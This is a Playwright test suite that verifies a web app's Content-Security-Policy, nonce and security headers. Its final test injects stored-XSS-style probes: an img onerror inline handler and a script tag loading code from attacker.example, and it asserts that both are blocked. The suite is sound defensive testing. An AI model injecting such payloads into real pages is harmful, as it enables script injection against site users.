import { expect, test, type ConsoleMessage, type Page } from '@playwright/test';

/**
 * The CSP gate. A Content-Security-Policy that nobody verifies is worse than none: it
 * looks like a control while silently breaking features or permitting what it claims to
 * forbid. This suite loads every page state with a violation listener attached and fails
 * on the first report, so the policy cannot rot.
 */

/** Chromium reports a blocked resource as a console error naming the directive. */
function watchViolations(page: Page): string[] {
  const violations: string[] = [];
  const onMessage = (message: ConsoleMessage) => {
    const text = message.text();
    if (/content security policy|refused to (load|execute|apply|connect)/i.test(text)) {
      violations.push(text);
    }
  };
  page.on('console', onMessage);
  page.on('pageerror', (error) => {
    if (/content security policy/i.test(error.message)) violations.push(error.message);
  });
  return violations;
}

const PAGES = ['/', '/?view=archived', '/search?q=injection', '/knowledge-base', '/retention', '/settings'];

test('every page renders with no CSP violation', async ({ page }) => {
  const violations = watchViolations(page);

  for (const path of PAGES) {
    await page.goto(path);
    // Hydration is when the nonced bootstrap scripts run; a broken policy shows up here.
    await page.waitForLoadState('networkidle');
    await expect(page.locator('header').first()).toBeVisible();
  }

  expect(violations, `CSP violations:\n${violations.join('\n')}`).toEqual([]);
});

test('the interactive workspace hydrates under the policy', async ({ page }) => {
  const violations = watchViolations(page);

  await page.goto('/');
  const cards = page.locator('a[href^="/assessments/"]');
  test.skip((await cards.count()) === 0, 'no projects seeded — run make seed');
  await cards.first().click();
  await page.waitForURL(/\/assessments\/[0-9a-f-]{36}/);

  // A dialog and a client component: both need JavaScript that the nonce must cover.
  const calculator = page.getByRole('button', { name: 'Calculator' });
  if (await calculator.count()) {
    await calculator.click();
    await expect(page.getByRole('dialog')).toBeVisible();
    await page.keyboard.press('Escape');
  }

  await page.goto('/');
  await page.getByRole('button', { name: 'New security review' }).click();
  await expect(page.getByRole('dialog')).toBeVisible();

  expect(violations, `CSP violations:\n${violations.join('\n')}`).toEqual([]);
});

test('the policy carries a nonce and forbids the dangerous sources', async ({ request }) => {
  const response = await request.get('/');
  const csp = response.headers()['content-security-policy'];
  expect(csp, 'no CSP header was sent').toBeTruthy();

  // A nonce per response, not a fixed string.
  expect(csp).toMatch(/script-src [^;]*'nonce-[a-f0-9]{32}'/);
  expect(csp).toContain("'strict-dynamic'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).toContain("base-uri 'none'");
  expect(csp).toContain("frame-ancestors 'none'");
  expect(csp).toContain("connect-src 'self'");

  // The whole point: no inline script, and no eval in the production build.
  const scriptSrc = /script-src ([^;]*)/.exec(csp ?? '')?.[1] ?? '';
  expect(scriptSrc).not.toContain("'unsafe-inline'");
  expect(scriptSrc).not.toContain("'unsafe-eval'");

  const second = await request.get('/');
  expect(second.headers()['content-security-policy']).not.toBe(csp);
});

test('the supporting headers are present', async ({ request }) => {
  const headers = (await request.get('/')).headers();
  expect(headers['x-content-type-options']).toBe('nosniff');
  expect(headers['x-frame-options']).toBe('DENY');
  expect(headers['referrer-policy']).toBe('no-referrer');
  expect(headers['cross-origin-opener-policy']).toBe('same-origin');
  expect(headers['permissions-policy']).toContain('geolocation=()');
  // Version disclosure serves no purpose on a tool holding client findings.
  expect(headers['x-powered-by']).toBeUndefined();
});

/**
 * Proves the policy is enforced rather than merely present, using the shape a stored XSS
 * payload actually takes: markup injected into the page.
 *
 * Note what is *not* asserted here. Under `strict-dynamic`, a script created with
 * `document.createElement('script')` and appended by already-running JavaScript is
 * allowed by design — that is the trade `strict-dynamic` makes, and an earlier version of
 * this test failed because it probed that path and read the pass as a hole. The threat
 * this app faces is parser-inserted markup from a finding body, which is what the two
 * probes below cover.
 */
test('markup injected into the page cannot execute', async ({ page }) => {
  await page.goto('/');

  const inlineHandlerFired = await page.evaluate(async () => {
    const marker = '__vulnvault_csp_handler__';
    const host = document.createElement('div');
    // Parser-inserted, exactly like a payload surviving into rendered HTML.
    host.innerHTML = `<img src="data:," onerror="window.${marker}=true">`;
    document.body.append(host);
    await new Promise((resolve) => setTimeout(resolve, 150));
    const fired = marker in window;
    host.remove();
    return fired;
  });
  expect(inlineHandlerFired, 'an inline event handler ran despite the CSP').toBe(false);

  const remoteScriptLoaded = await page.evaluate(async () => {
    const marker = '__vulnvault_csp_remote__';
    const host = document.createElement('div');
    host.innerHTML = `<script src="http://attacker.example/x.js" onload="window.${marker}=true"><\/script>`;
    document.body.append(host);
    await new Promise((resolve) => setTimeout(resolve, 150));
    const loaded = marker in window;
    host.remove();
    return loaded;
  });
  expect(remoteScriptLoaded, 'a third-party script loaded despite the CSP').toBe(false);
});
